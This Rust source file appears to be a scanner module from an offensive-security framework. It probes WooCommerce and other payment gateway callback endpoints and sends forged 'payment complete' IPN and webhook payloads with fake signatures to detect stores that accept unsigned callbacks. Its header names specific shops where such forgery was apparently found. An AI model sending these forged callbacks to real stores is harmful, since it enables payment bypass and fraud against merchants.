//! Payment Gateway Callback Fuzzer
//!
//! Tests WooCommerce / custom payment gateway callback endpoints for
//! forgery vulnerabilities. Sends crafted IPN / webhook payloads to
//! common gateway callback URLs and reports endpoints that respond
//! positively to unsigned or malformed callbacks.
//!
//! Based on findings from rebelspizza (PayFast IPN forgery with leaked
//! passphrase), vaperite (iPay/Ozow, Adumo, Payflex, Breaze gateways),
//! herbshack (Yoco), and tasteofcannabis (PayFast).

use anyhow::{Context, Result};
use colored::Colorize;
use std::time::Duration;

use crate::module::{Finding, FindingKind, ModuleCtx, ModuleOutcome};
use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::{build_http_client, cfg_prompt_default, cfg_prompt_yes_no, is_batch_mode};

/// Gateway callback paths to probe.
const GATEWAY_PATHS: &[(&str, &str)] = &[
    // WooCommerce gateway callbacks
    ("PayFast", "/?wc-api=WC_Gateway_PayFast"),
    ("PayFast (alt)", "/?wc-api=payfast"),
    ("iPay / Ozow", "/?wc-api=WC_Gateway_iPay"),
    ("iPay / Ozow (alt)", "/?wc-api=wc_gateway_ipay"),
    ("Ozow", "/?wc-api=ozow"),
    ("Adumo", "/?wc-api=adumoonline"),
    ("Payflex", "/?wc-api=payflex"),
    ("BACS", "/?wc-api=bacs"),
    ("Breaze", "/?wc-api=breaze"),
    ("Breaze (alt)", "/?wc-api=WC_Breaze"),
    ("Yoco", "/?wc-api=yoco"),
    ("Yoco (webhook)", "/wp-json/yoco/webhook"),
    ("PayPal Buttons", "/wp-json/paypal-buttons/create-order"),
    ("PayPal Webhooks", "/wp-json/wc/v3/paypal-webhooks"),
    ("Stripe Webhook", "/?wc-api=wc_gateway_stripe"),
    ("Stripe (alt)", "/wp-json/wc/v3/webhooks"),
    // Common non-WooCommerce IPN endpoints
    ("Generic IPN", "/payfast"),
    ("Generic IPN (alt)", "/ipn"),
    ("Generic Webhook", "/webhook"),
    ("Generic Callback", "/callback"),
    ("Generic Notify", "/notify"),
    ("Generic Return", "/return"),
    // Gateway REST endpoints
    ("Payment Gateways", "/wp-json/wc/v3/payment_gateways"),
];

/// Forged callback payloads mimicking various gateway formats.
const FORGED_PAYLOADS: &[(&str, &str, &[(&str, &str)])] = &[
    // PayFast ITN format (rebelspizza pattern)
    (
        "PayFast ITN (forged COMPLETE)",
        "application/x-www-form-urlencoded",
        &[
            ("m_payment_id", "99999"),
            ("pf_payment_id", "TEST99999"),
            ("payment_status", "COMPLETE"),
            ("amount_gross", "0.00"),
            ("amount_fee", "-0.00"),
            ("amount_net", "0.00"),
            ("item_name", "Test Order"),
            ("item_description", "Test"),
            ("email_address", "test@example.com"),
            ("name_first", "Test"),
            ("name_last", "User"),
            ("merchant_id", "10000000"),
            ("signature", "forged"),
        ],
    ),
    // iPay / Ozow format
    (
        "iPay/Ozow (forged notify)",
        "application/x-www-form-urlencoded",
        &[
            ("Hash", "00000000000000000000000000000000"),
            ("IsTest", "true"),
            ("HashCheck", "00000000000000000000000000000000"),
            ("OrderNumber", "99999"),
            ("Amount", "0.00"),
            ("TransactionReference", "TEST99999"),
            ("ResultCode", "0"),
            ("ResultDescription", "APPROVED"),
            ("PaymentMethod", "eft"),
            ("Customer", "test@example.com"),
        ],
    ),
    // Adumo JWT-style webhook (forged)
    ("Adumo (forged JWT webhook)", "application/json", &[]),
    // Yoco webhook format
    ("Yoco (forged webhook)", "application/json", &[]),
];

fn banner() {
    if is_batch_mode() {
        return;
    }
    crate::mprintln!(
        "{}",
        "╔══════════════════════════════════════════════════════════════╗".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Payment Gateway Callback Fuzzer                            ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "║   Tests IPN/webhook endpoints for forged-callback acceptance ║".cyan()
    );
    crate::mprintln!(
        "{}",
        "╚══════════════════════════════════════════════════════════════╝".cyan()
    );
    crate::mprintln!();
}

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "Payment Gateway Callback Fuzzer".to_string(),
        description: "Probes WooCommerce and custom payment gateway callback/IPN/webhook \
                      endpoints with forged payloads to detect misconfigured or unsigned \
                      callback handlers. Tests PayFast, iPay/Ozow, Adumo, Payflex, Yoco, \
                      Breaze, Stripe, and PayPal endpoints. Based on rebelspizza PayFast \
                      IPN forgery and vaperite multi-gateway findings."
            .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![
            "https://github.com/PayFast/plugin-woocommerce".to_string(),
            "https://developer.payfast.co.za/docs".to_string(),
            "https://developer.yoco.com".to_string(),
        ],
        disclosure_date: None,
        rank: ModuleRank::Good,
        default_port: None,
    }
}

fn url_with_scheme(t: &str) -> String {
    let trimmed = t.trim().trim_end_matches('/');
    if trimmed.starts_with("http://") || trimmed.starts_with("https://") {
        trimmed.to_string()
    } else {
        crate::utils::sanitize::build_base_url("https", trimmed, 443)
    }
}

/// Build a JSON body for Adumo-style webhooks.
fn adumo_json_body() -> String {
    r#"{"event":"payment.complete","data":{"orderId":"99999","amount":0,"currency":"ZAR","transactionId":"TEST99999","status":"COMPLETE"},"signature":"forged"}"#.to_string()
}

/// Build a JSON body for Yoco-style webhooks.
fn yoco_json_body() -> String {
    r#"{"type":"payment.succeeded","payload":{"checkoutId":"test_99999","orderId":"99999","amount":0,"currency":"ZAR","status":"succeeded"},"signature":"forged"}"#.to_string()
}

/// Heuristic: full HTML web pages (WordPress homepage fallback, SPA shells)
/// are not payment-gateway callback API responses.
fn is_html_document(body: &str) -> bool {
    let prefix = body.trim_start().chars().take(256).collect::<String>();
    let lower = prefix.to_ascii_lowercase();
    lower.starts_with("<!doctype html") || lower.starts_with("<html") || lower.contains("<head>")
}

/// Classify a benign baseline GET/empty-POST probe for handler discovery.
/// Baseline probes NEVER report CRITICAL (no forged payload has been sent yet).
fn classify_baseline(
    status: u16,
    body: &str,
    homepage_body: Option<&str>,
) -> Option<(&'static str, &'static str)> {
    if let Some(home) = homepage_body
        && !home.is_empty()
        && body == home
    {
        return None;
    }

    if is_html_document(body) {
        if status == 500 {
            return Some((
                "LOW",
                "endpoint returned HTTP 500 on baseline probe — investigate",
            ));
        }
        return None;
    }

    let body_lower = body.to_ascii_lowercase();
    let trimmed = body.trim();

    // Non-HTML gateway handler rejecting missing/invalid signature or returning WooCommerce `-1`
    if trimmed == "-1"
        || body_lower.contains("\"result\":-1")
        || body_lower.contains("\"result\": -1")
        || body_lower.contains("invalid signature")
        || body_lower.contains("signature mismatch")
        || body_lower.contains("invalid hash")
        || body_lower.contains("bad signature")
        || (body_lower.contains("signature")
            && (body_lower.contains("invalid") || body_lower.contains("missing")))
    {
        return Some((
            "INFO",
            "handler registered and active — signature validation present",
        ));
    }

    if status == 200 && body.len() > 10 && body.len() < 500 {
        return Some(("LOW", "handler returned non-HTML response — investigate"));
    }

    if status == 500 {
        return Some((
            "LOW",
            "handler exists but returns HTTP 500 on empty callback — investigate",
        ));
    }

    None
}

/// Classify a response to an actual forged IPN/webhook POST payload.
fn classify_forged_response(
    status: u16,
    body: &str,
    homepage_body: Option<&str>,
) -> Option<(&'static str, &'static str)> {
    if let Some(home) = homepage_body
        && !home.is_empty()
        && body == home
    {
        return None;
    }

    if is_html_document(body) {
        if status == 500 {
            return Some((
                "LOW",
                "handler crashed (HTTP 500) on forged input (possible DoS)",
            ));
        }
        return None;
    }

    let body_lower = body.to_ascii_lowercase();
    let trimmed = body.trim();

    let rejected = trimmed == "-1"
        || body_lower.contains("\"result\":-1")
        || body_lower.contains("\"result\": -1")
        || body_lower.contains("invalid")
        || body_lower.contains("failed")
        || body_lower.contains("denied")
        || body_lower.contains("rejected")
        || body_lower.contains("unauthorized")
        || body_lower.contains("forbidden")
        || body_lower.contains("mismatch")
        || body_lower.contains("error");

    // Positive indicators — only on 2xx non-HTML responses without rejection markers
    if (200..300).contains(&status)
        && !rejected
        && (body_lower.contains("payment complete")
            || body_lower.contains("order paid")
            || body_lower.contains("\"success\":true")
            || body_lower.contains("\"success\": true")
            || body_lower.contains("\"status\":\"approved\"")
            || body_lower.contains("\"status\": \"approved\"")
            || body_lower.contains("\"status\":\"complete\"")
            || body_lower.contains("\"status\": \"complete\"")
            || body_lower.contains("\"payment_status\":\"complete\""))
    {
        return Some((
            "CRITICAL",
            "accepts forged callback — payment bypass likely",
        ));
    }

    if rejected || body_lower.contains("signature") || body_lower.contains("hash") {
        return Some((
            "INFO",
            "handler registered and active — signature validation present",
        ));
    }

    if status == 500 {
        return Some((
            "LOW",
            "handler exists but crashes on forged input (possible DoS)",
        ));
    }

    if status == 200 && body.len() > 10 && body.len() < 500 {
        return Some((
            "LOW",
            "handler returned non-HTML 200 on forged callback — investigate",
        ));
    }

    None
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    let target = ctx
        .target
        .as_single()
        .context("payment_gateway_fuzzer requires a single-host target")?;
    banner();

    let mut outcome = ModuleOutcome::ok();
    let base = cfg_prompt_default("url", "Target base URL", &url_with_scheme(target)).await?;
    let base = base.trim_end_matches('/').to_string();
    let fuzz_payloads =
        cfg_prompt_yes_no("fuzz_payloads", "Send forged IPN/webhook payloads?", true).await?;
    if ctx.prompt_only {
        return Ok(outcome);
    }
    if ctx.is_cancelled() {
        return Ok(outcome);
    }

    let timeout_secs: u64 = ctx.options.get_or("timeout", 10u64);

    let client = build_http_client(Duration::from_secs(timeout_secs))?;

    crate::mprintln!("{}", format!("[*] Target: {}", base).cyan());
    crate::mprintln!(
        "{}",
        format!(
            "[*] Probing {} gateway callback paths...",
            GATEWAY_PATHS.len()
        )
        .cyan()
    );
    crate::mprintln!();

    // Capture homepage baseline so WordPress catch-all `/?wc-api=...` responses
    // that simply render `/` are not mistaken for active gateway handlers.
    ctx.rate_limit(target).await;
    let homepage_body: Option<String> = match client.get(format!("{}/", base)).send().await {
        Ok(resp) => match crate::utils::network::read_http_body_text_capped(
            resp,
            crate::utils::safe_io::DEFAULT_BODY_CAP,
        )
        .await
        {
            Ok(b) => Some(b),
            Err(e) => {
                tracing::debug!("homepage baseline body read failed: {e:#}");
                None
            }
        },
        Err(e) => {
            tracing::debug!("homepage baseline fetch failed: {e:#}");
            None
        }
    };

    let mut hits: Vec<(String, String, String, String)> = Vec::new();

    // Phase 1: Probe every gateway path with a benign GET + POST
    for (gateway_name, path) in GATEWAY_PATHS {
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(target).await;
        let full_url = format!("{}{}", base, path);

        // GET baseline
        let get_result = client.get(&full_url).send().await;
        let (get_status, get_body) = match get_result {
            Ok(resp) => {
                let s = resp.status().as_u16();
                let b = match crate::utils::network::read_http_body_text_capped(
                    resp,
                    crate::utils::safe_io::DEFAULT_BODY_CAP,
                )
                .await
                {
                    Ok(b) => b,
                    Err(e) => {
                        crate::meprintln!(
                            "  [!] body read failed for {} {}: {}",
                            gateway_name,
                            path,
                            e
                        );
                        continue;
                    }
                };
                (s, b)
            }
            Err(e) => {
                tracing::debug!("gateway request: {e:#}");
                crate::mprintln!(
                    "{}",
                    format!("  [-] {} {} (unreachable)", gateway_name, path).dimmed()
                );
                continue;
            }
        };

        let get_class = classify_baseline(get_status, &get_body, homepage_body.as_deref());
        // POST baseline (empty)
        if ctx.is_cancelled() {
            break;
        }
        ctx.rate_limit(target).await;
        let post_result = client
            .post(&full_url)
            .header("Content-Type", "application/x-www-form-urlencoded")
            .send()
            .await;
        let (post_status, post_class) = match post_result {
            Ok(resp) => {
                let s = resp.status().as_u16();
                let b = match crate::utils::network::read_http_body_text_capped(
                    resp,
                    crate::utils::safe_io::DEFAULT_BODY_CAP,
                )
                .await
                {
                    Ok(b) => b,
                    Err(e) => {
                        crate::meprintln!(
                            "  [!] POST body read failed for {} {}: {}",
                            gateway_name,
                            path,
                            e
                        );
                        String::new()
                    }
                };
                (s, classify_baseline(s, &b, homepage_body.as_deref()))
            }
            Err(e) => {
                tracing::debug!("POST request: {e:#}");
                (0, None)
            }
        };

        let best = match (get_class, post_class) {
            (Some(g), Some(p)) => {
                let g_prio = match g.0 {
                    "INFO" => 3,
                    "LOW" => 2,
                    _ => 1,
                };
                let p_prio = match p.0 {
                    "INFO" => 3,
                    "LOW" => 2,
                    _ => 1,
                };
                if g_prio >= p_prio {
                    Some((get_status, g))
                } else {
                    Some((post_status, p))
                }
            }
            (Some(g), None) => Some((get_status, g)),
            (None, Some(p)) => Some((post_status, p)),
            (None, None) => None,
        };

        if let Some((hit_status, (severity, msg))) = best {
            let colored_sev = match severity {
                "CRITICAL" => severity.red().bold().to_string(),
                "INFO" => severity.cyan().to_string(),
                _ => severity.yellow().to_string(),
            };
            crate::mprintln!(
                "[{}] {} {} -> status={}  {}",
                colored_sev,
                gateway_name,
                path,
                hit_status,
                msg.dimmed()
            );
            hits.push((
                gateway_name.to_string(),
                path.to_string(),
                severity.to_string(),
                msg.to_string(),
            ));
        } else if get_status < 400 {
            crate::mprintln!(
                "{}",
                format!(
                    "  [--] {} {} status={} (no callback signal)",
                    gateway_name, path, get_status
                )
                .dimmed()
            );
        }
    }

    // Phase 2: Send forged payloads to confirmed-active endpoints
    if fuzz_payloads && !hits.is_empty() && !ctx.is_cancelled() {
        crate::mprintln!();
        crate::mprintln!(
            "{}",
            "[*] Phase 2: Sending forged IPN/webhook payloads...".bold()
        );

        let mut active_paths: Vec<String> = hits.iter().map(|(_, p, _, _)| p.clone()).collect();
        active_paths.sort();
        active_paths.dedup();

        'payloads: for (payload_name, content_type, fields) in FORGED_PAYLOADS {
            for path in &active_paths {
                if ctx.is_cancelled() {
                    break 'payloads;
                }
                ctx.rate_limit(target).await;
                let full_url = format!("{}{}", base, path);

                let result = if *content_type == "application/json" {
                    let body = match *payload_name {
                        n if n.contains("Adumo") => adumo_json_body(),
                        n if n.contains("Yoco") => yoco_json_body(),
                        _ => String::new(),
                    };
                    if body.is_empty() {
                        continue;
                    }
                    client
                        .post(&full_url)
                        .header("Content-Type", *content_type)
                        .body(body)
                        .send()
                        .await
                } else {
                    let form: String = fields
                        .iter()
                        .map(|(k, v)| {
                            format!(
                                "{}={}",
                                crate::utils::url_encode(k),
                                crate::utils::url_encode(v)
                            )
                        })
                        .collect::<Vec<_>>()
                        .join("&");
                    client
                        .post(&full_url)
                        .header("Content-Type", *content_type)
                        .body(form)
                        .send()
                        .await
                };

                match result {
                    Ok(resp) => {
                        let status = resp.status().as_u16();
                        let body = match crate::utils::network::read_http_body_text_capped(
                            resp,
                            crate::utils::safe_io::DEFAULT_BODY_CAP,
                        )
                        .await
                        {
                            Ok(b) => b,
                            Err(e) => {
                                crate::meprintln!(
                                    "  [!] body read failed for payload {}: {}",
                                    payload_name,
                                    e
                                );
                                continue;
                            }
                        };
                        if let Some((severity, msg)) =
                            classify_forged_response(status, &body, homepage_body.as_deref())
                        {
                            let colored_sev = match severity {
                                "CRITICAL" => severity.red().bold().to_string(),
                                "INFO" => severity.cyan().to_string(),
                                _ => severity.yellow().to_string(),
                            };
                            crate::mprintln!(
                                "[{}] {} @ {} -> status={}  {}",
                                colored_sev,
                                payload_name,
                                path,
                                status,
                                msg.dimmed()
                            );
                            hits.push((
                                format!("{} @ {}", payload_name, path),
                                path.to_string(),
                                severity.to_string(),
                                msg.to_string(),
                            ));
                        } else {
                            crate::mprintln!(
                                "{}",
                                format!(
                                    "  [--] {} @ {} status={} (rejected)",
                                    payload_name, path, status
                                )
                                .dimmed()
                            );
                        }
                    }
                    Err(e) => {
                        tracing::debug!("Forged payload probe failed: {e}");
                    }
                }
            }
        }
    }

    // Summary and findings
    crate::mprintln!();
    crate::mprintln!("{}", "=== Payment Gateway Fuzz Results ===".bold());
    crate::mprintln!("  Target: {}", base);
    if hits.is_empty() {
        crate::mprintln!(
            "  {}",
            "No active payment gateway callbacks detected.".green()
        );
    } else {
        let critical = hits.iter().filter(|(_, _, s, _)| s == "CRITICAL").count();
        let info_count = hits.iter().filter(|(_, _, s, _)| s == "INFO").count();
        crate::mprintln!(
            "{}",
            format!(
                "  {} findings: {} CRITICAL, {} INFO, {} LOW",
                hits.len(),
                critical,
                info_count,
                hits.len() - critical - info_count
            )
            .yellow()
        );

        for (name, path, severity, msg) in &hits {
            let kind = if severity == "CRITICAL" {
                FindingKind::Vulnerable
            } else {
                FindingKind::Note
            };
            outcome.findings.push(Finding {
                target: target.to_string(),
                kind,
                message: format!("Payment gateway '{}' at {}{}: {}", name, base, path, msg),
                data: Some(serde_json::json!({
                    "gateway": name,
                    "path": path,
                    "severity": severity,
                    "detail": msg,
                })),
            });
        }
    }

    crate::mprintln!();
    crate::mprintln!(
        "{}",
        "[*] Note: False negatives possible. Manual review of active endpoints recommended."
            .yellow()
    );
    crate::mprintln!(
        "{}",
        "[*] For PayFast: test signature generation with known passphrase.".dimmed()
    );

    Ok(outcome)
}

crate::register_native_module!(
    crate::module::Category::Scanners,
    "payment_gateway_fuzzer",
    native
);
